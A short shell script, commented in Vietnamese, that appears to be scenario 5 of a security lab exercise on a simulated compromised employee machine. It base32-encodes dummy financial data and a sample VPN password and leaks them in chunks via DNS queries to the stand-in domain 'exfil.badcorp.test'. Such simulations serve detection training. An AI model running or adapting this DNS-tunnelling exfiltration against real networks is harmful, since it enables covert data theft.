#!/bin/sh
# KỊCH BẢN 5 — Rò rỉ dữ liệu qua DNS tunneling (chạy trên mophong-nhanvien — máy đã bị chiếm)
DATA="BAO CAO TAI CHINH Q4 - DOANH THU 182 TY - KHACH HANG VIP: Cong ty ABC, Cong ty XYZ - MAT KHAU VPN: Corp@2026!"
echo "$DATA" | base32 | tr -d '=\n' | tr 'A-Z' 'a-z' | fold -w 50 | nl -w1 -s. | while read line; do
  dig +short @10.66.0.20 "$line.exfil.badcorp.test" >/dev/null 2>&1; sleep 0.5
done
echo "[+] Đã rò rỉ dữ liệu qua DNS"
